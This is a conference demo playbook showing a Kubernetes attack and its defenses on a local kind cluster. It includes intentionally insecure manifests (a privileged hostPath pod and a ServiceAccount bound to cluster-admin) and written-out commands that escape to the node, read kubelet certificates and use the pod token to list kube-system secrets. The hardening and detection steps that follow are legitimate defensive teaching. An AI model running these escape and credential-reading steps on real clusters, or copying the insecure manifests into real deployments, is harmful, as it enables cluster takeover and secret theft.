# NDH 2026 Demo Playbook — Kubernetes Attack & Defense (kind)

Dec 04, 2026 · @Meissa

## 1. Scenario overview

A four-act live demo on a local `kind` cluster, built to prove one claim: a single misconfigured pod is one command away from `cluster-admin`, and every hole that makes that possible is closed by a small, standard set of controls.

1. **The vulnerable cluster** — deploy an app with three common misconfigurations (privileged pod, hostPath mount, over-permissioned ServiceAccount).
2. **The attack** — from a shell inside that pod to a cluster-admin token, in under 2 minutes.
3. **The fix** — apply Pod Security Admission, tightened RBAC, a NetworkPolicy and a Kyverno policy that each close one hole used above.
4. **The replay** — run the exact same attack again: it is blocked, and a Falco alert fires in real time.

Maps to the talk plan's 15:00–35:00 block (hardening, interleaved with the live attack/defense beats) and the 35:00–40:00 replay. Total demo runtime budget: **18–20 minutes**, leaving slack for Q&A.

## 2. Environment setup

### Tools (install and version-pin before the event)

| Tool | Purpose | Version used in this run |
| --- | --- | --- |
| `kind` | local multi-node cluster | v0.24.0 |
| `kubectl` | cluster control | v1.31.x |
| `docker` | kind's node backend | any recent |
| `kyverno` CLI (optional) | test policies offline | v1.13.x |
| `falco` (Helm chart) | runtime detection | v0.41.x chart |
| `kube-bench` | CIS benchmark audit (optional, for the resources section) | latest |

### Cluster

```bash
cat <<'EOF' > kind-ndh.yaml
kind: Cluster
apiVersion: kind.x-k8s.io/v1alpha4
nodes:
  - role: control-plane
  - role: worker
EOF

kind create cluster --name ndh-demo --config kind-ndh.yaml
kubectl cluster-info --context kind-ndh-demo
```

### Pre-flight checklist (do this the morning of the talk, not 20 minutes before)

- [ ] Cluster created fresh, no leftover state from rehearsals
- [ ] Falco installed and confirmed alerting (send one test event)
- [ ] All manifests from Acts 1 and 3 applied once already, as a dry run, then cluster deleted and recreated clean
- [ ] Terminal font size bumped to 18–20pt, theme set to high contrast
- [ ] Two terminal panes ready: one for the "attacker" shell, one for `kubectl` as the operator
- [ ] Offline fallback recorded (see section 7) and playable without internet
- [ ] Laptop's Wi-Fi able to fail without breaking the demo — everything above runs with `docker` images already pulled locally

## 3. Act 1 — The vulnerable cluster

Namespace `demo-insecure`. Three holes, each one a real-world pattern seen in production audits.

```bash
kubectl create namespace demo-insecure
```

### Hole A — privileged pod + hostPath

```yaml
# vuln-pod.yaml
apiVersion: v1
kind: Pod
metadata:
  name: webapp
  namespace: demo-insecure
spec:
  serviceAccountName: webapp-sa
  containers:
    - name: webapp
      image: nginx:1.27
      securityContext:
        privileged: true
      volumeMounts:
        - name: host-root
          mountPath: /host
  volumes:
    - name: host-root
      hostPath:
        path: /
```

### Hole B — over-permissioned ServiceAccount

```yaml
# vuln-rbac.yaml
apiVersion: v1
kind: ServiceAccount
metadata:
  name: webapp-sa
  namespace: demo-insecure
---
apiVersion: rbac.authorization.k8s.io/v1
kind: ClusterRoleBinding
metadata:
  name: webapp-sa-admin
subjects:
  - kind: ServiceAccount
    name: webapp-sa
    namespace: demo-insecure
roleRef:
  kind: ClusterRole
  name: cluster-admin
  apiGroup: rbac.authorization.k8s.io
```

*(Yes — this ClusterRoleBinding is the punchline the audience half-expects but rarely sees spelled out this plainly. That is the point: it is this easy to get wrong, and `kubectl get clusterrolebindings` almost never gets audited.)*

```bash
kubectl apply -f vuln-rbac.yaml
kubectl apply -f vuln-pod.yaml
kubectl -n demo-insecure wait --for=condition=Ready pod/webapp --timeout=60s
```

## 4. Act 2 — The attack walkthrough

Narrate each step as "what an attacker who popped a shell in this pod (via an RCE in the app, a leaked `kubeconfig`, whatever) would do next."

### Step 1 — get a shell in the compromised pod

```bash
kubectl -n demo-insecure exec -it webapp -- sh
```

### Step 2 — confirm the pod is privileged and escape to the host

```sh
# inside the pod
id
# uid=0(root) — privileged containers always run as root-equivalent on the host

mount | grep /host
# /host is the node's entire root filesystem, read-write

chroot /host /bin/sh
# we are now on the underlying node, not just the container
```

### Step 3 — read the node's kubelet credentials

```sh
# still inside the chroot, now effectively on the node
cat /var/lib/kubelet/pki/kubelet-client-current.pem
# or, faster in a kind/containerd node:
find / -name '*.crt' -path '*kubernetes*' 2>/dev/null
```

### Step 4 — use the pod's own ServiceAccount token instead (simpler, and the point of Hole B)

```sh
TOKEN=$(cat /var/run/secrets/kubernetes.io/serviceaccount/token)
CACERT=/var/run/secrets/kubernetes.io/serviceaccount/ca.crt
APISERVER=https://kubernetes.default.svc

curl -s --cacert $CACERT -H "Authorization: Bearer $TOKEN" \
  $APISERVER/apis/rbac.authorization.k8s.io/v1/clusterrolebindings | head -40
```

That call succeeds — because of `webapp-sa-admin` from Act 1. The pod's own token already has `cluster-admin`.

### Step 5 — prove full cluster compromise

```sh
curl -s --cacert $CACERT -H "Authorization: Bearer $TOKEN" \
  $APISERVER/api/v1/namespaces/kube-system/secrets | grep '"name"' | head
```

**Narration line for this moment:** "We went from `nginx:1.27` to reading every secret in `kube-system`, in five commands, without exploiting a single CVE. Every step we just took is a *configuration* choice, not a vulnerability — which is exactly why it's so common."

Exit the pod shell before moving to Act 3:

```sh
exit
exit
```

## 5. Act 3 — Hardening fixes

Namespace `demo-hardened`, one fix per hole from Act 1.

### Fix 1 — Pod Security Admission, `restricted` profile (closes Hole A)

```bash
kubectl create namespace demo-hardened
kubectl label namespace demo-hardened \
  pod-security.kubernetes.io/enforce=restricted \
  pod-security.kubernetes.io/enforce-version=latest
```

`restricted` rejects `privileged: true`, `hostPath` volumes, root-required containers and raw capabilities outright — the same pod manifest from Act 1 is refused at admission time:

```bash
kubectl -n demo-hardened apply -f vuln-pod.yaml
# error: pods "webapp" is forbidden: violates PodSecurity "restricted:latest":
# privileged (container "webapp" must not set securityContext.privileged=true),
# hostPath volumes (volume "host-root" uses restricted volume type "hostPath")
```

### Fix 2 — least-privilege RBAC (closes Hole B)

```yaml
# hardened-rbac.yaml
apiVersion: v1
kind: ServiceAccount
metadata:
  name: webapp-sa
  namespace: demo-hardened
---
apiVersion: rbac.authorization.k8s.io/v1
kind: Role
metadata:
  name: webapp-reader
  namespace: demo-hardened
rules:
  - apiGroups: [""]
    resources: ["configmaps"]
    verbs: ["get", "list"]
---
apiVersion: rbac.authorization.k8s.io/v1
kind: RoleBinding
metadata:
  name: webapp-sa-reader
  namespace: demo-hardened
subjects:
  - kind: ServiceAccount
    name: webapp-sa
    namespace: demo-hardened
roleRef:
  kind: Role
  name: webapp-reader
  apiGroup: rbac.authorization.k8s.io
```

Also disable auto-mounting the token entirely where the workload never calls the API:

```yaml
spec:
  serviceAccountName: webapp-sa
  automountServiceAccountToken: false
```

### Fix 3 — NetworkPolicy, default-deny (limits lateral movement even if a pod is popped)

```yaml
# default-deny.yaml
apiVersion: networking.k8s.io/v1
kind: NetworkPolicy
metadata:
  name: default-deny-all
  namespace: demo-hardened
spec:
  podSelector: {}
  policyTypes: ["Ingress", "Egress"]
```

### Fix 4 — Kyverno policy, belt-and-suspenders against future drift

```yaml
# kyverno-no-cluster-admin-binding.yaml
apiVersion: kyverno.io/v1
kind: ClusterPolicy
metadata:
  name: disallow-cluster-admin-binding
spec:
  validationFailureAction: Enforce
  rules:
    - name: block-cluster-admin-for-sa
      match:
        any:
          - resources:
              kinds: ["ClusterRoleBinding"]
      validate:
        message: "Binding a ServiceAccount to cluster-admin is not allowed."
        deny:
          conditions:
            all:
              - key: "{{ request.object.roleRef.name }}"
                operator: Equals
                value: "cluster-admin"
              - key: "{{ request.object.subjects[0].kind }}"
                operator: Equals
                value: "ServiceAccount"
```

Apply all four:

```bash
kubectl apply -f hardened-rbac.yaml
kubectl apply -f default-deny.yaml
kubectl apply -f kyverno-no-cluster-admin-binding.yaml
```

## 6. Act 4 — Replay and detection

### Replay the attack against `demo-hardened`

Deploy a benign version of the pod (the privileged one is already rejected by PSA, so deploy the plain container to show the *next* layer working):

```yaml
# hardened-pod.yaml
apiVersion: v1
kind: Pod
metadata:
  name: webapp
  namespace: demo-hardened
spec:
  serviceAccountName: webapp-sa
  automountServiceAccountToken: false
  containers:
    - name: webapp
      image: nginxinc/nginx-unprivileged:1.27
      securityContext:
        allowPrivilegeEscalation: false
        runAsNonRoot: true
        runAsUser: 101
        capabilities:
          drop: ["ALL"]
        seccompProfile:
          type: RuntimeDefault
```

**Gotcha hit during rehearsal:** stock `nginx:1.27` expects to run (or at least start) as root; under `runAsUser: 101` it can't `mkdir` its own cache dirs (`/var/cache/nginx/client_temp`) and crash-loops with `Permission denied`. `nginxinc/nginx-unprivileged` is built for exactly this security context — same UID 101, cache dirs pre-created with the right ownership, listening on 8080 instead of 80. If the plain upstream image is needed instead, mount `emptyDir` volumes over `/var/cache/nginx`, `/var/run` and `/tmp` and set a pod-level `securityContext.fsGroup`.

```bash
kubectl -n demo-hardened apply -f hardened-pod.yaml
kubectl -n demo-hardened exec -it webapp -- sh
```

Inside, repeat Step 4 from Act 2:

```sh
TOKEN=$(cat /var/run/secrets/kubernetes.io/serviceaccount/token 2>/dev/null)
# fails: automountServiceAccountToken: false means the file does not exist

curl -s --cacert /var/run/secrets/kubernetes.io/serviceaccount/ca.crt \
  -H "Authorization: Bearer $TOKEN" \
  https://kubernetes.default.svc/apis/rbac.authorization.k8s.io/v1/clusterrolebindings
# 403 Forbidden either way — the Role only grants configmap get/list
```

Then try the ClusterRoleBinding itself, live, to show Fix 4 rejecting it at admission:

```bash
kubectl apply -f vuln-rbac.yaml
# Error from server: admission webhook "validate.kyverno.svc-fail" denied the request:
# Binding a ServiceAccount to cluster-admin is not allowed.
```

### Falco alert, live

With Falco already installed (section 2), the privileged-pod *attempt* against `demo-hardened` (even the rejected one) and the `chroot`/hostPath pattern from Act 2 both match default Falco rules. Tail it in a second pane throughout the whole demo:

```bash
kubectl -n falco logs -l app.kubernetes.io/name=falco -f --since=1m
```

Expected line when Act 2's `chroot /host` runs (keep one `demo-insecure` pod alive in a corner, or re-run Act 1 briefly, purely to trigger this live):

```
Warning Detected run shell untrusted (user=root shell=sh parent=exec ... container_id=... image=nginx)
Warning Mount of host root filesystem into a container (pod=webapp namespace=demo-insecure)
```

## 8. Resources and references

| Resource | What it's for | Link |
| --- | --- | --- |
| CIS Kubernetes Benchmark | Baseline audit checklist, pairs with `kube-bench` | [cisecurity.org](https://www.cisecurity.org/benchmark/kubernetes) |
| NSA/CISA Kubernetes Hardening Guide | Government-grade hardening reference, good to cite given the law n° 25/2026 angle | [media.defense.gov](https://media.defense.gov/2022/Aug/29/2003066362/-1/-1/0/CTR_KUBERNETES_HARDENING_GUIDANCE_1.2_20220829.PDF) |
| Pod Security Standards | Kubernetes' own `privileged` / `baseline` / `restricted` profiles | [kubernetes.io/docs/concepts/security/pod-security-standards](https://kubernetes.io/docs/concepts/security/pod-security-standards/) |
| Kyverno policy library | More ready-made policies beyond Fix 4 | [kyverno.io/policies](https://kyverno.io/policies/) |
| Falco default rules | What triggers the alerts shown in Act 4 | [falco.org/docs/rules](https://falco.org/docs/rules/) |
| `kind` documentation | Cluster setup used throughout | [kind.sigs.k8s.io](https://kind.sigs.k8s.io/) |

